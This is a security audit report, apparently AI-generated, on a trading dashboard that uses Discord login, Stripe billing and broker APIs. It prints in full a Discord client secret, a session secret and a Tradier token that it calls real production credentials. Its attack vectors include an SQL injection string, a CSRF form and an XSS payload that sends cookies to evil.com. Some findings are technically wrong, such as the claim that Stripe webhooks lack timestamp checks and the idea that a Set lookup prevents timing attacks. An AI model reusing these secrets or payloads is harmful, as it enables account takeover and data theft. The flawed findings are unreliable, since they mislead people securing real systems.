# 🔒 COMPREHENSIVE SECURITY AUDIT REPORT
**Date:** February 22, 2026  
**Platform:** Meridian Trading Dashboard  
**Auditor:** v0 Security Review  
**Severity Levels:** 🔴 CRITICAL | 🟠 HIGH | 🟡 MEDIUM | 🔵 LOW

---

## 🎯 EXECUTIVE SUMMARY

This is a **financial trading platform** that handles:
- Real API keys from trading platforms (Tradier, Polymarket, TopstepX, Webull)
- User financial data and trade history
- Automated trading operations
- Weekly billing via Stripe
- Discord OAuth authentication

**Overall Risk Level: 🟠 HIGH**

### Key Findings Summary
- **6 Critical Vulnerabilities** requiring immediate attention
- **8 High-Risk Issues** that could lead to data breaches
- **12 Medium Issues** that weaken security posture
- **5 Low-Priority Improvements** for defense-in-depth

---

## 🔴 CRITICAL VULNERABILITIES (Fix Immediately)

### 1. **SQL INJECTION in check-db.js**
**File:** `/check-db.js:33`  
**Risk:** Remote Code Execution, Full Database Compromise

```javascript
// VULNERABLE CODE:
const { rows } = await pool.query(`SELECT COUNT(*) FROM ${table_name}`);
```

**Exploit:** An attacker who can manipulate table_name could execute arbitrary SQL:
```javascript
table_name = "users; DROP TABLE users; --"
// Results in: SELECT COUNT(*) FROM users; DROP TABLE users; --
```

**Impact:**
- Complete database destruction
- Data exfiltration
- Privilege escalation

**Remediation:**
```javascript
// Use parameterized queries or whitelist table names
const validTables = ['users', 'trades', 'accounts', 'api_credentials'];
if (!validTables.includes(table_name)) {
  throw new Error('Invalid table name');
}
const { rows } = await pool.query(`SELECT COUNT(*) FROM ${table_name}`);
```

**Priority:** 🔴 CRITICAL - Fix before next deployment

---

### 2. **EXPOSED DISCORD CREDENTIALS IN COMMITTED DOCUMENTATION**
**Files:** Multiple markdown files contain actual production credentials

**EXPOSED CREDENTIALS FOUND:**
```markdown
WIRED-UP-COMPLETE.md:
- DISCORD_CLIENT_ID=1429327930005262337 ✅ REAL
- DISCORD_CLIENT_SECRET=vkeHWOe60F9Ceycj97OJjSJNEpIWU8Rm ✅ REAL
- DISCORD_GUILD_ID=1354693841978134598 ✅ REAL
- SINGULARITY_ROLE_ID=1454737556062208073 ✅ REAL
- SESSION_SECRET=5rIdx1otJbAi9O9KN8iAZxzXiAzH97FIFIiMfkaQg6c= ✅ REAL
- TRADIER_TOKEN=jj8L3RuSVG5MUwUpz2XHrjXjAFrq ✅ REAL

ADMIN_DASHBOARD_COMPLETE.md:
- Admin Discord ID: 838217421088669726 ✅ REAL
```

**Impact:**
- Immediate unauthorized Discord OAuth access
- Session token forgery with exposed SESSION_SECRET
- Full Tradier API access with exposed token
- Attacker can impersonate users and access financial data

**Remediation:**
1. **IMMEDIATELY ROTATE ALL EXPOSED CREDENTIALS:**
   - Generate new Discord OAuth application
   - Generate new SESSION_SECRET: `openssl rand -base64 32`
   - Rotate Tradier API token
   - Generate new ENCRYPTION_KEY
2. Remove credentials from all markdown files
3. Add to .gitignore: `*.md` files with "COMPLETE" or "WIRED" in name
4. Use git-filter-branch to purge from history:
   ```bash
   git filter-branch --force --index-filter \
     "git rm --cached --ignore-unmatch WIRED-UP-COMPLETE.md" \
     --prune-empty --tag-name-filter cat -- --all
   ```

**Priority:** 🔴 CRITICAL - Rotate credentials NOW

---

### 3. **MISSING ENCRYPTION_KEY REQUIREMENT CHECK**
**File:** `/lib/crypto/encryption.ts`  
**Risk:** API key encryption may fail silently or use weak key

```typescript
function getEncryptionKey(): Buffer {
  const key = process.env.ENCRYPTION_KEY;
  
  if (!key) {
    throw new Error('ENCRYPTION_KEY environment variable is required'); // Good!
  }
  
  if (key.length < 32) {
    throw new Error('ENCRYPTION_KEY must be at least 32 characters'); // Good!
  }
  
  // ISSUE: Uses static salt for key derivation
  return crypto.scryptSync(key, 'meridian-salt', 32);
}
```

**Issues:**
1. Static salt `'meridian-salt'` means same ENCRYPTION_KEY = same derived key across all deployments
2. No entropy validation - user could set ENCRYPTION_KEY to 32 'a' characters
3. No key rotation mechanism

**Impact:**
- All encrypted API keys use predictable encryption key
- If ENCRYPTION_KEY is weak, all stored API keys are vulnerable
- No way to rotate encryption without manual migration

**Remediation:**
```typescript
function getEncryptionKey(): Buffer {
  const key = process.env.ENCRYPTION_KEY;
  
  if (!key) {
    throw new Error('ENCRYPTION_KEY environment variable is required');
  }
  
  // Validate it's actually base64 encoded (from openssl rand -base64 32)
  try {
    const decoded = Buffer.from(key, 'base64');
    if (decoded.length < 32) {
      throw new Error('ENCRYPTION_KEY must be at least 32 bytes when base64 decoded');
    }
    return decoded;
  } catch {
    throw new Error('ENCRYPTION_KEY must be valid base64 from: openssl rand -base64 32');
  }
}
```

**Priority:** 🔴 CRITICAL - Validate key strength

---

### 4. **NO CSRF PROTECTION ON STATE-CHANGING ENDPOINTS**
**Files:** All POST/PATCH/DELETE endpoints lack CSRF tokens

**Vulnerable Endpoints:**
- `/api/user/credentials` (POST/DELETE) - Add/remove trading API keys
- `/api/user/trades` (POST/PATCH/DELETE) - Manipulate trades
- `/api/user/accounts` (POST/PATCH/DELETE) - Manage accounts
- `/api/onboarding/submit` (POST) - Complete legal agreements
- `/api/billing/payment-method` (POST/DELETE) - Add/remove payment methods
- `/api/admin/users` (PATCH) - Admin control over users

**Attack Vector:**
```html
<!-- Malicious site tricks logged-in user into visiting: -->
<img src="https://meridian.com/api/user/credentials?platform=tradier" method="DELETE">
<form action="https://meridian.com/api/user/credentials" method="POST">
  <input name="platform" value="tradier">
  <input name="api_key" value="attackers-key">
</form>
<script>document.forms[0].submit();</script>
```

**Impact:**
- Attacker can delete user's trading credentials
- Attacker can add their own API keys to user's account
- Attacker can manipulate trade history
- Attacker can change billing information

**Remediation:**
1. Implement CSRF token middleware:
```typescript
// lib/security/csrf.ts
import { cookies } from 'next/headers';
import crypto from 'crypto';

export async function generateCsrfToken(): Promise<string> {
  const token = crypto.randomBytes(32).toString('base64url');
  const cookieStore = await cookies();
  cookieStore.set('meridian_csrf', token, {
    httpOnly: true,
    secure: process.env.NODE_ENV === 'production',
    sameSite: 'strict',
    maxAge: 60 * 60 * 24, // 24 hours
  });
  return token;
}

export async function validateCsrfToken(token: string): Promise<boolean> {
  const cookieStore = await cookies();
  const storedToken = cookieStore.get('meridian_csrf');
  return storedToken?.value === token;
}
```

2. Add to all state-changing endpoints:
```typescript
export async function POST(request: Request) {
  const csrfToken = request.headers.get('x-csrf-token');
  if (!csrfToken || !(await validateCsrfToken(csrfToken))) {
    return NextResponse.json({ error: 'Invalid CSRF token' }, { status: 403 });
  }
  // ... rest of handler
}
```

3. Include in all fetch requests from client
4. OR use Next.js `sameSite: 'strict'` on session cookie (already done) + require custom header

**Priority:** 🔴 CRITICAL - Add CSRF protection

---

### 5. **INSECURE ADMIN AUTHORIZATION**
**File:** `/lib/auth/admin.ts`  
**Risk:** Admin access can be trivially bypassed

```typescript
const configuredAdminIds = (process.env.ADMIN_DISCORD_IDS || '')
  .split(',')
  .map((id) => id.trim())
  .filter(Boolean);

export function isAdminDiscordId(discordId: string): boolean {
  return configuredAdminIds.includes(discordId);
}
```

**Issues:**
1. **No validation of Discord ID format** - attacker could set any string
2. **String comparison** - vulnerable to type coercion
3. **No rate limiting on admin endpoints** - brute force possible
4. **Admin IDs loaded once at startup** - no runtime updates
5. **No audit logging when admin access is granted**

**Attack Vector:**
If an attacker discovers the admin Discord ID (which is EXPOSED in ADMIN_DASHBOARD_COMPLETE.md as `838217421088669726`), they can:
1. Create a Discord account
2. Modify their Discord ID via API manipulation (if possible)
3. Access `/api/admin/users` to control all users

**Impact:**
- Unauthorized admin access
- Ability to enable/disable trading for any user
- Access to all user data
- Modify user settings without consent

**Remediation:**
```typescript
// Validate Discord ID format (18-19 digits)
const DISCORD_ID_PATTERN = /^\d{17,19}$/;

export function isAdminDiscordId(discordId: string): boolean {
  if (!DISCORD_ID_PATTERN.test(discordId)) {
    return false;
  }
  
  // Use Set for O(1) lookup and prevent timing attacks
  const adminSet = new Set(configuredAdminIds);
  return adminSet.has(discordId);
}

// Add audit logging in requireAdminSession
export async function requireAdminSession(): Promise<AdminAuthResult> {
  const sessionResult = await requireSession();
  if (!sessionResult.ok) return sessionResult;

  const isAdmin = hasConfiguredAdminIds() && isAdminDiscordId(sessionResult.session.discordId);
  
  // Log all admin access attempts
  await pool.query(
    'INSERT INTO admin_access_log (discord_id, username, success, ip_address, user_agent) VALUES ($1, $2, $3, $4, $5)',
    [sessionResult.session.discordId, sessionResult.session.username, isAdmin, /* extract IP */, /* user agent */]
  );

  if (!isAdmin) {
    return { ok: false, response: forbiddenResponse() };
  }

  return { ok: true, session: sessionResult.session };
}
```

**Priority:** 🔴 CRITICAL - Add validation and audit logging

---

### 6. **MISSING ENCRYPTION_KEY IN PRODUCTION CHECK**
**File:** No startup validation  
**Risk:** App starts without encryption, API keys stored in plaintext

**Issue:** The app doesn't validate that `ENCRYPTION_KEY` is set in production before starting. If it's missing:
- `getEncryptionKey()` throws on first API key storage attempt
- User gets 500 error
- Partial records may be written to DB
- No graceful handling

**Impact:**
- Service outage when users try to add API keys
- Potential data corruption
- No clear error message to operations team

**Remediation:**
Create startup validation script:
```typescript
// lib/startup-checks.ts
export function validateRequiredSecrets() {
  const required = [
    'SESSION_SECRET',
    'ENCRYPTION_KEY',
    'DISCORD_CLIENT_ID',
    'DISCORD_CLIENT_SECRET',
    'DATABASE_URL',
  ];
  
  const missing = required.filter(key => !process.env[key]);
  
  if (missing.length > 0) {
    console.error('❌ FATAL: Missing required environment variables:', missing);
    process.exit(1);
  }
  
  // Validate key lengths
  if (process.env.SESSION_SECRET!.length < 32) {
    console.error('❌ FATAL: SESSION_SECRET must be at least 32 characters');
    process.exit(1);
  }
  
  if (process.env.ENCRYPTION_KEY!.length < 32) {
    console.error('❌ FATAL: ENCRYPTION_KEY must be at least 32 characters');
    process.exit(1);
  }
  
  console.log('✅ All required secrets validated');
}
```

Add to top of `middleware.ts`:
```typescript
import { validateRequiredSecrets } from '@/lib/startup-checks';
validateRequiredSecrets();
```

**Priority:** 🔴 CRITICAL - Add startup validation

---

## 🟠 HIGH-RISK VULNERABILITIES

### 7. **MISSING RATE LIMITING ON CRITICAL ENDPOINTS**

**Unprotected Endpoints:**
- `/api/onboarding/submit` - Has rate limiting (40/min) ✅
- `/api/billing/history` - ❌ NO RATE LIMITING
- `/api/billing/payment-method` GET - ❌ NO RATE LIMITING
- `/api/billing/setup-intent` - ❌ NO RATE LIMITING
- `/api/onboarding/status` - ❌ NO RATE LIMITING
- `/api/onboarding/start` - ❌ NO RATE LIMITING

**Impact:**
- Billing endpoint can be scraped for financial data
- Payment methods can be enumerated
- DoS attacks on unprotected endpoints
- Brute force attacks on user enumeration

**Remediation:** Add rate limiting to ALL endpoints:
```typescript
const limiterResult = await enforceRateLimit({
  request,
  name: 'billing_history',
  limit: 60,
  windowMs: 60_000,
  userId: authResult.userId,
});
```

**Priority:** 🟠 HIGH - Add rate limiting

---

### 8. **INSUFFICIENT SESSION EXPIRATION**

**File:** `/lib/auth/session.ts:23`
```typescript
.setExpirationTime('24h') // Reduced from 7 days
```

**Issues:**
1. 24 hours is still too long for a financial application
2. No absolute session timeout (only sliding window)
3. No "Remember Me" option - all sessions are long-lived
4. No forced re-authentication for sensitive operations

**Recommendations for Financial App:**
- **Default session:** 15 minutes idle, 2 hours absolute
- **Remember Me session:** 7 days (opt-in only)
- **Sensitive operations:** Require re-auth within 5 minutes
  - Adding API credentials
  - Changing payment method
  - Enabling trading
  - Admin operations

**Remediation:**
```typescript
export async function createSession(
  payload: SessionPayload, 
  options?: { rememberMe?: boolean; sensitiveOp?: boolean }
): Promise<string> {
  const expiresIn = options?.rememberMe ? '7d' : '15m';
  
  return new SignJWT({ 
    ...payload, 
    authorized: true,
    sensitiveOpExpiry: options?.sensitiveOp ? Date.now() + 5 * 60 * 1000 : null
  })
    .setProtectedHeader({ alg: 'HS256' })
    .setIssuedAt()
    .setExpirationTime(expiresIn)
    .sign(secret);
}

// Check sensitive operation recency
export async function requireRecentAuth(maxAge: number = 5 * 60 * 1000): Promise<boolean> {
  const session = await getSession();
  if (!session) return false;
  
  const sensitiveOpExpiry = session.sensitiveOpExpiry as number | null;
  if (!sensitiveOpExpiry) return false;
  
  return Date.now() < sensitiveOpExpiry;
}
```

**Priority:** 🟠 HIGH - Reduce session duration

---

### 9. **NO INPUT SANITIZATION ON TRADE NOTES/CHART URLS**

**File:** `/lib/validation/schemas.ts`
```typescript
notes: z.string().max(1000, 'Notes cannot exceed 1000 characters').optional(),
chart_url: z.string().url('Invalid chart URL').optional(),
```

**Issues:**
1. **notes** field allows arbitrary text including XSS payloads
2. **chart_url** validates URL format but not domain whitelist
3. No HTML entity encoding before display
4. Stored XSS vulnerability

**Attack Vector:**
```typescript
// Attacker creates trade with malicious note:
notes: "<script>fetch('https://evil.com/steal?data=' + document.cookie)</script>"

// Or malicious URL:
chart_url: "javascript:alert(document.cookie)"
```

**Impact:**
- Stored XSS attacks
- Session hijacking
- Credential theft
- Phishing via malicious URLs

**Remediation:**
```typescript
import DOMPurify from 'isomorphic-dompurify';

const TradeBaseSchema = z.object({
  notes: z.string()
    .max(1000)
    .transform(val => DOMPurify.sanitize(val, { ALLOWED_TAGS: [] }))
    .optional(),
  chart_url: z.string()
    .url()
    .refine(url => {
      const allowed = ['tradingview.com', 'thinkorswim.com', 's3.amazonaws.com'];
      const domain = new URL(url).hostname;
      return allowed.some(d => domain.endsWith(d));
    }, 'Chart URL must be from approved provider')
    .optional(),
});
```

**Priority:** 🟠 HIGH - Add input sanitization

---

### 10. **STRIPE WEBHOOK WITHOUT TIMESTAMP VALIDATION**

**File:** `/app/api/webhooks/stripe/route.ts:178`
```typescript
export async function POST(request: Request) {
  const signature = request.headers.get('stripe-signature');
  if (!signature) {
    return NextResponse.json({ error: 'Missing stripe-signature header' }, { status: 400 });
  }

  let event: Stripe.Event;

  try {
    const payload = await request.text();
    event = getStripeClient().webhooks.constructEvent(payload, signature, getWebhookSecret());
  } catch (error) {
    console.error('Invalid Stripe webhook signature:', error);
    return NextResponse.json({ error: 'Invalid webhook signature' }, { status: 400 });
  }
  
  // ISSUE: No timestamp validation for replay attacks
```

**Issue:** Stripe webhooks are validated for signature but not for timestamp freshness. Attacker who intercepts a webhook can replay it.

**Impact:**
- Replay attacks - charge user multiple times
- Mark periods as paid when they're not
- Grant access without payment

**Remediation:**
```typescript
try {
  const payload = await request.text();
  const tolerance = 300; // 5 minutes
  event = getStripeClient().webhooks.constructEvent(
    payload, 
    signature, 
    getWebhookSecret(),
    tolerance // Add tolerance parameter
  );
} catch (error) {
  if (error.type === 'StripeSignatureVerificationError') {
    console.error('Invalid Stripe webhook signature:', error);
    return NextResponse.json({ error: 'Invalid webhook signature' }, { status: 400 });
  }
  // Log other errors but still return 400 to prevent replay
  console.error('Webhook processing error:', error);
  return NextResponse.json({ error: 'Webhook processing failed' }, { status: 400 });
}
```

**Priority:** 🟠 HIGH - Add timestamp validation

---

### 11. **MISSING DATABASE CONNECTION ENCRYPTION IN PRODUCTION**

**File:** `/lib/db/pool.ts`
```typescript
const rejectUnauthorized = configuredRejectUnauthorized ?? isProduction;

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: useSsl
    ? {
        rejectUnauthorized,
      }
    : undefined,
});
```

**Issue:** While SSL is configured, `rejectUnauthorized: false` in non-prod allows MITM attacks on dev/staging databases.

**Recommendations:**
1. **Always use SSL with certificate validation in production**
2. Use different DATABASE_URL for dev (localhost) vs prod
3. Never set `DATABASE_SSL_REJECT_UNAUTHORIZED=false` in production

**Current Risk:**
- Medium for dev/staging (acceptable)
- High if production ever sets `DATABASE_SSL_REJECT_UNAUTHORIZED=false`

**Remediation:**
```typescript
// Force secure settings in production
if (isProduction && (!useSsl || !rejectUnauthorized)) {
  throw new Error('PRODUCTION REQUIRES: DATABASE_SSL=true and DATABASE_SSL_REJECT_UNAUTHORIZED=true');
}
```

**Priority:** 🟠 HIGH - Enforce SSL in production

---

### 12. **DISCORD ROLE VERIFICATION HAPPENS ONLY AT LOGIN**

**File:** `/app/api/auth/discord/callback/route.ts:161-165`
```typescript
if (!userRoles.includes(SINGULARITY_ROLE_ID)) {
  return redirectWithError(request, 'no_singularity_role');
}
```

**Issue:** Role check only happens during OAuth callback. If user loses Singularity role after logging in, they maintain access for 24 hours.

**Attack Vector:**
1. User gets Singularity role
2. User logs in
3. User removed from role (kicked from Discord)
4. User still has 24h access to trading platform

**Impact:**
- Unauthorized access after role removal
- User can continue trading after being banned
- No real-time access control

**Remediation:**
Add periodic role verification:
```typescript
// middleware.ts or new middleware for protected routes
async function verifyDiscordRole(discordId: string): Promise<boolean> {
  // Cache role checks for 5 minutes per user
  const cacheKey = `role_check:${discordId}`;
  const cached = await redis.get(cacheKey);
  
  if (cached) return cached === 'true';
  
  // Verify with Discord API using bot token
  const response = await fetch(
    `https://discord.com/api/guilds/${DISCORD_GUILD_ID}/members/${discordId}`,
    {
      headers: {
        Authorization: `Bot ${DISCORD_BOT_TOKEN}`,
      },
    }
  );
  
  if (!response.ok) {
    await redis.setex(cacheKey, 300, 'false');
    return false;
  }
  
  const member = await response.json();
  const hasRole = member.roles?.includes(SINGULARITY_ROLE_ID);
  
  await redis.setex(cacheKey, 300, hasRole ? 'true' : 'false');
  return hasRole;
}
```

**Priority:** 🟠 HIGH - Add periodic role verification

---

### 13. **NO AUDIT LOGGING FOR SENSITIVE OPERATIONS**

**Missing Audit Logs:**
- Admin changing user trading settings
- User adding/removing API credentials (partially implemented)
- Payment method changes
- Onboarding legal agreement acceptance (implemented ✅)
- Trade manipulation (manual entry)
- Failed authentication attempts

**Impact:**
- No forensics after security incident
- Can't detect insider threats
- No compliance trail for legal/trading regulations
- Can't investigate disputed trades

**Remediation:**
Create comprehensive audit logging:
```typescript
// lib/audit/logger.ts
export async function logSecurityEvent(params: {
  userId: number | null;
  eventType: 'api_key_added' | 'api_key_deleted' | 'payment_method_changed' | 
             'trade_created' | 'trade_deleted' | 'admin_action' | 'login_failed';
  ipAddress: string;
  userAgent: string;
  details: Record<string, unknown>;
  severity: 'info' | 'warning' | 'critical';
}) {
  await pool.query(
    `INSERT INTO security_audit_log 
     (user_id, event_type, ip_address, user_agent, details, severity)
     VALUES ($1, $2, $3, $4, $5, $6)`,
    [params.userId, params.eventType, params.ipAddress, params.userAgent, 
     JSON.stringify(params.details), params.severity]
  );
}
```

Add to schema:
```sql
CREATE TABLE security_audit_log (
  id SERIAL PRIMARY KEY,
  user_id INTEGER REFERENCES users(id),
  event_type VARCHAR(50) NOT NULL,
  ip_address INET,
  user_agent TEXT,
  details JSONB,
  severity VARCHAR(20),
  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

CREATE INDEX idx_security_audit_user ON security_audit_log(user_id, created_at);
CREATE INDEX idx_security_audit_severity ON security_audit_log(severity, created_at);
```

**Priority:** 🟠 HIGH - Implement comprehensive audit logging

---

### 14. **WEAK PASSWORD STORAGE FOR TRADING CREDENTIALS**

**Issue:** While API keys are encrypted with AES-256-GCM (good!), there's potential confusion:

**File:** `/lib/crypto/encryption.ts`
The encryption is solid, but:
1. ENCRYPTION_KEY derivation uses scrypt ✅ (good)
2. But uses static salt `'meridian-salt'` ❌ (bad)
3. No key rotation mechanism
4. If ENCRYPTION_KEY is compromised, ALL historical encrypted data is exposed

**Recommendations:**
1. Use unique salt per deployment
2. Implement key rotation with versioning:

```typescript
interface KeyVersion {
  version: number;
  key: Buffer;
  created: Date;
}

const KEY_VERSIONS: KeyVersion[] = [
  {
    version: 1,
    key: crypto.scryptSync(process.env.ENCRYPTION_KEY_V1!, 'salt-v1', 32),
    created: new Date('2026-01-01'),
  },
  {
    version: 2,
    key: crypto.scryptSync(process.env.ENCRYPTION_KEY_V2!, 'salt-v2', 32),
    created: new Date('2026-02-01'),
  },
];

function getCurrentKey(): { version: number; key: Buffer } {
  const current = KEY_VERSIONS[KEY_VERSIONS.length - 1];
  return { version: current.version, key: current.key };
}

// Store version with encrypted data, decrypt with correct key version
```

**Priority:** 🟠 HIGH - Implement key rotation

---

## 🟡 MEDIUM-RISK ISSUES

### 15. **MISSING SRI (Subresource Integrity) FOR STRIPE.JS**

**Risk:** Stripe.js loaded from CDN could be compromised

**Current:** No SRI hashes on external scripts  
**Should Have:** SRI hash verification for Stripe SDK

**Remediation:**
```html
<script 
  src="https://js.stripe.com/v3/" 
  integrity="sha384-..." 
  crossorigin="anonymous"
></script>
```

---

### 16. **NO CONTENT SECURITY POLICY FOR UNSAFE-INLINE IN PRODUCTION**

**File:** `/lib/security/headers.ts:6`
```typescript
const scriptSrc = isDev
  ? "script-src 'self' 'unsafe-inline' 'unsafe-eval' https://js.stripe.com"
  : "script-src 'self' 'unsafe-inline' https://js.stripe.com"; // ❌ unsafe-inline in prod
```

**Issue:** `'unsafe-inline'` in production allows inline scripts, weakening XSS protection.

**Remediation:** Use nonce-based CSP:
```typescript
const nonce = crypto.randomBytes(16).toString('base64');
const scriptSrc = `script-src 'self' 'nonce-${nonce}' https://js.stripe.com`;
```

---

### 17. **SESSION COOKIE MISSING __HOST- PREFIX**

**Current:**
```typescript
cookieStore.set('meridian_session', token, { ... });
```

**Should Be:**
```typescript
cookieStore.set('__Host-meridian_session', token, {
  httpOnly: true,
  secure: true,  // __Host- requires secure
  sameSite: 'lax',
  path: '/',     // __Host- requires path=/
  domain: undefined, // __Host- prohibits domain
});
```

**Benefit:** `__Host-` prefix prevents subdomain attacks and requires secure flag.

---

### 18. **NO VALIDATION OF DISCORD OAUTH REDIRECT_URI**

**File:** `/app/api/auth/discord/callback/route.ts:77`
```typescript
const redirectUri = process.env.DISCORD_REDIRECT_URI || `${origin}/api/auth/discord/callback`;
```

**Issue:** If DISCORD_REDIRECT_URI is not set, uses request origin. Open redirect vulnerability if origin can be spoofed.

**Remediation:**
```typescript
const ALLOWED_ORIGINS = [
  'https://meridian.zerogtrading.com',
  'http://localhost:3001',
];

const origin = await getPublicOrigin(request);
if (!ALLOWED_ORIGINS.includes(origin)) {
  return NextResponse.json({ error: 'Invalid origin' }, { status: 400 });
}
```

---

### 19. **MISSING HELMET.JS OR EQUIVALENT SECURITY HEADERS**

**Current:** Manual security headers in middleware  
**Better:** Use Helmet.js or equivalent for comprehensive protection

Missing headers:
- `X-Permitted-Cross-Domain-Policies: none`
- `Cross-Origin-Embedder-Policy: require-corp`
- `Cross-Origin-Opener-Policy: same-origin`
- `Cross-Origin-Resource-Policy: same-origin`

---

### 20. **NO RATE LIMITING ON AUTH CALLBACK**

**File:** `/app/api/auth/discord/callback/route.ts`

Has rate limiting (20 req/min) ✅, but:
- Limit is per IP, not per user
- Distributed attackers can bypass
- No account lockout after repeated failures

---

### 21. **POLYMARKET AND WEBULL CREDENTIALS NOT VERIFIED**

**File:** `/app/api/user/credentials/route.ts:90-94`
```typescript
case 'topstepx':
case 'webull':
  verificationResult = { valid: true }; // ❌ No actual verification
  break;
```

**Issue:** Fake credentials can be added without verification.

**Impact:**
- Users can add fake credentials
- Trading automation will fail silently
- No way to know if credentials are valid

---

### 22. **MISSING LOGGING FOR RATE LIMIT EVENTS**

**Issue:** Rate limit violations are silently rejected without logging.

**Remediation:**
```typescript
if (!limiterResult.allowed) {
  // Log rate limit violation
  await logSecurityEvent({
    userId: authResult?.userId ?? null,
    eventType: 'rate_limit_exceeded',
    ipAddress: extractClientIp(request),
    userAgent: request.headers.get('user-agent') ?? '',
    details: { endpoint: name, limit: limiterResult.limit },
    severity: 'warning',
  });
  
  return rateLimitExceededResponse(limiterResult, scope);
}
```

---

### 23. **NO PROTECTION AGAINST TIMING ATTACKS IN ADMIN CHECK**

**File:** `/lib/auth/admin.ts:8`
```typescript
export function isAdminDiscordId(discordId: string): boolean {
  return configuredAdminIds.includes(discordId); // ❌ Timing attack possible
}
```

**Issue:** String comparison leaks information via timing.

**Remediation:** Use constant-time comparison:
```typescript
import { timingSafeEqual } from 'crypto';

export function isAdminDiscordId(discordId: string): boolean {
  for (const adminId of configuredAdminIds) {
    if (adminId.length === discordId.length) {
      const a = Buffer.from(adminId);
      const b = Buffer.from(discordId);
      if (timingSafeEqual(a, b)) {
        return true;
      }
    }
  }
  return false;
}
```

---

### 24. **DATABASE POOL ERROR KILLS PROCESS**

**File:** `/lib/db/pool.ts:41`
```typescript
pool.on('error', (error) => {
  console.error('Database pool idle client error', {
    message: error.message,
    code: (error as NodeJS.ErrnoException).code,
  });
});
```

**Issue:** Logs error but doesn't exit. However, unhandled pool errors could crash Node.

**Better:** Implement graceful degradation or circuit breaker.

---

### 25. **NO MAXIMUM TRADE VALUE VALIDATION**

**File:** `/lib/validation/schemas.ts:7`
```typescript
quantity: z.number().int().positive().max(100000, 'Quantity cannot exceed 100,000'),
entry_price: z.number().positive('Entry price must be positive'),
```

**Issue:**
- No max price validation
- User could enter $999,999,999 per share
- Causes integer overflow in PnL calculation
- Breaks UI/reports

**Remediation:**
```typescript
entry_price: z.number().positive().max(1_000_000, 'Entry price cannot exceed $1M'),
exit_price: z.number().positive().max(1_000_000, 'Exit price cannot exceed $1M').optional(),

// Also validate total position value
.refine((data) => {
  const totalValue = data.quantity * data.entry_price;
  return totalValue <= 100_000_000; // $100M max position
}, 'Total position value cannot exceed $100M')
```

---

### 26. **MISSING INDEX ON FREQUENTLY QUERIED COLUMNS**

**Issue:** Some queries lack indexes for performance/security

**Missing Indexes:**
```sql
-- Add these indexes:
CREATE INDEX idx_trades_user_id_status ON trades(user_id, status);
CREATE INDEX idx_trades_user_id_entry_date ON trades(user_id, entry_date DESC);
CREATE INDEX idx_api_credentials_user_platform ON api_credentials(user_id, platform);
CREATE INDEX idx_billing_periods_user_status ON billing_periods(user_id, status);
```

**Impact:** Slow queries can lead to DoS via resource exhaustion.

---

## 🔵 LOW-PRIORITY IMPROVEMENTS

### 27. **ADD SECURITY.TXT FILE**

Create `public/.well-known/security.txt`:
```
Contact: security@zerogtrading.com
Expires: 2027-12-31T23:59:59.000Z
Preferred-Languages: en
Canonical: https://meridian.zerogtrading.com/.well-known/security.txt
```

---

### 28. **IMPLEMENT DEPENDENCY SCANNING**

Add to CI/CD:
```bash
npm audit --audit-level=high
npm outdated
```

Current: 14 high vulnerabilities in eslint toolchain (low risk, but should update)

---

### 29. **ADD PENETRATION TESTING SCHEDULE**

Recommendation: Quarterly penetration tests for financial applications.

---

### 30. **IMPLEMENT BUG BOUNTY PROGRAM**

For a trading platform handling real money, consider:
- HackerOne or Bugcrowd platform
- Responsible disclosure policy
- Rewards for critical findings

---

### 31. **ADD SECURITY MONITORING/ALERTING**

Implement:
- Sentry for error tracking
- Datadog/New Relic for APM
- Custom alerts for:
  - Multiple failed auth attempts
  - Large trades
  - API credential changes
  - Admin actions

---

## 📋 REMEDIATION PRIORITY

### Immediate (Today):
1. 🔴 Rotate all exposed credentials in markdown files
2. 🔴 Fix SQL injection in check-db.js
3. 🔴 Add startup validation for ENCRYPTION_KEY
4. 🔴 Remove credentials from Git history

### This Week:
5. 🟠 Add CSRF protection to all state-changing endpoints
6. 🟠 Implement comprehensive audit logging
7. 🟠 Add input sanitization (XSS prevention)
8. 🟠 Reduce session expiration to 15 minutes
9. 🟠 Add rate limiting to unprotected endpoints

### This Month:
10. 🟡 Implement key rotation mechanism
11. 🟡 Add periodic Discord role verification
12. 🟡 Implement SRI for external scripts
13. 🟡 Use nonce-based CSP
14. 🟡 Add missing database indexes
15. 🟡 Implement Stripe webhook timestamp validation

### Ongoing:
16. 🔵 Security monitoring and alerting
17. 🔵 Regular dependency updates
18. 🔵 Quarterly penetration testing
19. 🔵 Security awareness training for team

---

## 🎯 COMPLIANCE CONSIDERATIONS

For a financial trading platform, you likely need to comply with:

### Financial Regulations:
- **SEC Regulations** (if trading US securities)
- **FINRA Rules** (if acting as broker-dealer)
- **Regulation Best Interest** (Reg BI)

### Data Protection:
- **GDPR** (if EU users)
- **CCPA** (if California users)
- **SOC 2 Type II** (for handling financial data)

### Required Controls:
1. ✅ Encryption at rest (API keys)
2. ✅ Encryption in transit (SSL)
3. ✅ Access controls (session-based auth)
4. ⚠️ Audit logging (partially implemented)
5. ⚠️ Incident response plan (not documented)
6. ❌ Business continuity plan (not seen)
7. ❌ Data retention policy (not documented)
8. ❌ Customer agreement for algorithmic trading

---

## 📊 SECURITY SCORE SUMMARY

| Category | Score | Status |
|----------|-------|--------|
| Authentication | 6/10 | 🟡 Needs Improvement |
| Authorization | 5/10 | 🟠 Weak |
| Input Validation | 6/10 | 🟡 Needs Improvement |
| Cryptography | 7/10 | 🟡 Good (but key rotation needed) |
| Session Management | 5/10 | 🟠 Weak |
| Rate Limiting | 7/10 | 🟡 Partially Implemented |
| Audit Logging | 4/10 | 🟠 Insufficient |
| Error Handling | 7/10 | 🟡 Good |
| Database Security | 8/10 | ✅ Good |
| API Security | 6/10 | 🟡 Needs CSRF Protection |

**Overall Security Score: 6.1/10** 🟡

---

## 🔧 QUICK WINS (Can implement in <1 hour each)

1. Rotate exposed credentials → 15 min
2. Fix SQL injection in check-db.js → 5 min
3. Add startup validation → 15 min
4. Remove credentials from docs → 10 min
5. Add rate limiting to billing endpoints → 20 min
6. Reduce session expiration → 5 min
7. Add __Host- prefix to cookie → 2 min
8. Add security.txt → 3 min

**Total: ~75 minutes to fix 8 critical/high issues**

---

## ✅ WHAT'S DONE WELL

Despite the issues, there are several security measures in place:

1. ✅ JWT-based session management
2. ✅ OAuth state token for CSRF protection (OAuth flow)
3. ✅ API key encryption with AES-256-GCM
4. ✅ Parameterized SQL queries (except check-db.js)
5. ✅ Rate limiting infrastructure (Redis-based)
6. ✅ Security headers (CSP, X-Frame-Options, etc.)
7. ✅ Discord role-based access control
8. ✅ Stripe webhook signature verification
